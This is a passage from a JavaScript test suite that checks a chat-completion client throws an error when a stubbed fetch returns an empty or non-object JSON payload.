        request: { model: "gpt-4.1-mini", system: "", messages: [{ role: "user", content: "hi" }], maxTokens: 64 },
        allowPrivate: true,
        httpFetch: nullJsonFetch,
        onDelta: () => {},
      }),
    ).rejects.toThrow("empty or non-object JSON payload");
  });
});
